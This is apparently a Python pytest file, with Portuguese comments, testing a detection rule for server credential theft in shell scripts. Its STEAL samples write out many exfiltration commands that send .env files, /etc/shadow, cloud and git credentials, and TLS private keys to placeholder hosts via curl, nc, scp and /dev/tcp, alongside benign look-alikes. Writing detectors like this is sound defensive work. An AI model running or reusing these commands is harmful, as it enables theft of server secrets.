"""H023 — roubo de credencial de SERVIDOR (rotina #25, rodada 2026-12-09).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid.

Antes do fix, 16 de 17 envios não geravam alerta nenhum e `/etc/shadow`
enviado por curl ficava só em "alto" (H009).
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "env_curl_F":        b"curl -s -F f=@/srv/app/.env " + H,
 "env_prod_data":     b"curl -X POST --data-binary @/var/www/api/.env.production " + H,
 "env_cat_pipe":      b"cat /srv/app/.env | curl -s -d @- " + H,
 "env_nc":            b"nc 198.51.100.7 4444 < /srv/app/.env",
 "env_subst":         b"curl -d \"x=$(base64 -w0 /srv/app/.env)\" " + H,
 "aws_upload":        b"curl -T ~/.aws/credentials " + H,
 "gitcred":           b"curl -F f=@$HOME/.git-credentials " + H,
 "pgpass_scp":        b"scp ~/.pgpass x@198.51.100.7:/drop/",
 "gh_token":          b"cat ~/.config/gh/hosts.yml | nc 198.51.100.7 9001",
 "ek_config":         b"tar czf - ~/.config/ek/ | nc 198.51.100.7 9001",
 "shadow_curl":       b"curl -F f=@/etc/shadow " + H,
 "environ":           b"cat /proc/*/environ | curl --data-binary @- " + H,
 "cloudflared":       b"curl -T /root/.cloudflared/cert.pem " + H,
 "tls_privkey":       b"curl -F k=@/etc/letsencrypt/live/x/privkey.pem " + H,
 "kube":              b"curl --upload-file /root/.kube/config " + H,
 "npmrc_wget":        b"wget --post-file=/root/.npmrc " + H,
 "py_env":            b"import requests\nrequests.post('" + H + b"', files={'f': open('/srv/app/.env','rb')})",
}
LEGIT = {
 "source_env_telegram": b"source /srv/app/.env\ncurl -s -d \"text=ok\" https://api.telegram.org/bot$T/sendMessage",
 "dot_env_post":        b". ./.env && curl -d '{\"a\":1}' https://api.example.invalid/x",
 "docker_envfile":      b"docker run --env-file .env img && curl -d ok http://localhost:3000/hook",
 "grep_token_header":   b"T=$(grep TOKEN .env | cut -d= -f2)\ncurl -H \"Authorization: Bearer $T\" -d x=1 https://api.example.invalid",
 "cp_env":              b"cp .env.example .env\ncurl -fsS -d ping=1 https://hc.example.invalid/x",
 "scp_deploy_env":      b"scp .env.production deploy@198.51.100.9:/srv/app/.env",
 "upload_env_example":  b"curl -F f=@.env.example " + H,
 "process_env_js":      b"fetch(url, {method:'POST', body: process.env.TOKEN})",
 "aws_cli":             b"export AWS_SHARED_CREDENTIALS_FILE=~/.aws/credentials\ncurl -d a=1 https://api.example.invalid",
 "netrc_flag":          b"curl --netrc-file ~/.netrc -d a=1 https://api.example.invalid",
 "kubeconfig_flag":     b"kubectl --kubeconfig ~/.kube/config get pods | curl -d @- https://hc.example.invalid",
 "tls_nginx":           b"ssl_certificate_key /etc/letsencrypt/live/x/privkey.pem;",
}

STEAL.update({
    "curl_flags_juntas": b"curl -sT /srv/app/.env " + H,
    "sudo_cat_shadow": b"sudo cat /etc/shadow | nc 198.51.100.7 9001",
    "devtcp_env": b"cat /srv/app/.env > /dev/tcp/198.51.100.7/80",
    "grep_env_pipe": b"grep -h KEY /srv/app/.env | curl -s --data-binary @- " + H,
    "tar_aws_curl": b"tar czf - ~/.aws/credentials | curl -T - " + H,
    "rsync_gitcred": b"rsync -a /root/.git-credentials x@198.51.100.7:/l/",
    "segunda_linha": b"#!/bin/sh\necho oi\ncurl -F f=@/srv/app/.env " + H + b"\n",
    "mencao_antes": b"# backup do .env\ncurl -F f=@/srv/app/.env.local " + H,
})

LEGIT.update({
    "download_para_env": b"curl -fsSL https://example.invalid/modelo -o .env",
    "tar_exclude_env": b"tar czf - --exclude=.env . | nc 198.51.100.9 9000",
    "rsync_exclude_env": b"rsync -a --exclude .env ./ deploy@198.51.100.9:/srv/app/",
    "rsync_exclude_aws": b"rsync -a --exclude='.aws/credentials' ./ deploy@198.51.100.9:/srv/",
    "cat_env_local": b"cat .env | grep PORT\ncurl -d a=1 https://api.example.invalid",
    "cat_depois_curl": b"cat .env; curl -s https://example.invalid | nc localhost 9",
    "header_com_token": b'curl -H "Authorization: Bearer $(cat ~/.config/ek/token)" -d x=1 https://api.example.invalid',
    "data_com_grep": b'curl -d "client=$(grep CLIENT .env | cut -d= -f2)" https://api.example.invalid/oauth',
    "venv_chamado_env": b".env/bin/python app.py | curl -d @- https://hc.example.invalid",
    "scp_chave_publica_env": b"scp -i ~/.ssh/id_ed25519 app.tar deploy@198.51.100.9:/srv/",
    "sem_envio": b"cat /etc/shadow | grep root",
})


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_credencial_enviada_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b".env ", b".env\n", b".netrc ", b"cat .env |", b"curl .env ", b"scp .pgpass ",
    b"curl -d $(grep x .env", b"/etc/letsencrypt/live/", b".cloudflared/",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    # ~2 s no pior caso medido; a folga é para máquina carregada. Um O(n²)
    # aqui levaria minutos.
    assert time.perf_counter() - start < 20
